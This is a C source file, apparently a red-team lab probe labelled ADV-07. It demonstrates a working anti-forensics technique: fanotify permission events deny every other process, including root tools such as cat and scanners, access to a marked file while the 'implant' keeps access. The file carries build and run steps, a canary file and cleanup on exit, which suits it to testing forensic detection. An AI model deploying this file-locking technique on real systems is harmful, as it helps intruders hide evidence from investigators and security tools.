/*
 * ADV-07 — fanotify anti-forensics file locker
 * Technique: mark a file with FAN_OPEN_PERM/FAN_ACCESS_PERM and answer FAN_DENY
 * to every open/access attempt from OTHER processes. The file stays on disk but
 * scanners, triage tools, cat/cp/dd are all denied. Only this process (the
 * "implant") can still touch the content.
 *
 * Source: InfoGuard Labs fanotify research 2025 (see RESEARCH_DIGEST_20261202.md)
 *
 * Build:  gcc -O2 -o /tmp/adv07 probes/adv07_fanotify_lock.c
 * Run:    sudo /tmp/adv07 /tmp/<canary>_locked.txt        (root/CAP_SYS_ADMIN)
 * Test:   cat /tmp/<canary>_locked.txt   → Permission denied from another shell
 *         sudo cat ...                    → still denied (permission model)
 * Cleanup: kill the probe (SIGINT removes the mark)
 */
#define _GNU_SOURCE
#include <fcntl.h>
#include <poll.h>
#include <signal.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/fanotify.h>
#include <sys/types.h>

static volatile sig_atomic_t stop = 0;
static void on_sig(int _) { (void)_; stop = 1; }

int main(int argc, char **argv)
{
    if (argc < 2) {
        fprintf(stderr, "usage: %s <file-to-lock> [canary]\n", argv[0]);
        return 2;
    }
    const char *path   = argv[1];
    const char *canary = (argc > 2) ? argv[2] : "adv07_canary";

    /* Prepare the target file so there is real content to protect. */
    FILE *f = fopen(path, "w");
    if (!f) { perror("fopen target"); return 2; }
    fprintf(f, "ADV-07 locked secret: %s\n", canary);
    fclose(f);

    int fa_fd = fanotify_init(FAN_CLOEXEC | FAN_CLASS_CONTENT,
                              O_RDONLY | O_LARGEFILE);
    if (fa_fd < 0) { perror("fanotify_init (need root/CAP_SYS_ADMIN)"); return 3; }

    uint64_t mask = FAN_OPEN_PERM | FAN_ACCESS_PERM | FAN_OPEN_EXEC_PERM;
    if (fanotify_mark(fa_fd, FAN_MARK_ADD, mask, AT_FDCWD, path) < 0) {
        perror("fanotify_mark"); return 4;
    }
    printf("[adv07] holding lock on %s (pid %d) — try: cat %s\n",
           path, getpid(), path);
    fflush(stdout);

    signal(SIGINT, on_sig);
    signal(SIGTERM, on_sig);

    struct pollfd pfd = { .fd = fa_fd, .events = POLLIN };
    char buf[8192];
    while (!stop) {
        if (poll(&pfd, 1, 1000) <= 0) continue;
        ssize_t n = read(fa_fd, buf, sizeof buf);
        if (n <= 0) continue;
        for (const char *p = buf; p < buf + n;) {
            const struct fanotify_event_metadata *md =
                (const struct fanotify_event_metadata *)p;
            pid_t pid = md->pid;
            /* Deny everyone except ourselves (the implant). */
            struct fanotify_response resp = {
                .fd = md->fd,
                .response = (pid == getpid()) ? FAN_ALLOW : FAN_DENY,
            };
            write(fa_fd, &resp, sizeof resp);
            if (pid != getpid())
                printf("[adv07] DENIED open/access by pid %d\n", pid);
            fflush(stdout);
            p += md->event_len;
        }
    }

    /* Cleanup — restore access so the lab stays usable. */
    fanotify_mark(fa_fd, FAN_MARK_REMOVE, mask, AT_FDCWD, path);
    printf("[adv07] mark removed, file readable again\n");
    close(fa_fd);
    return 0;
}
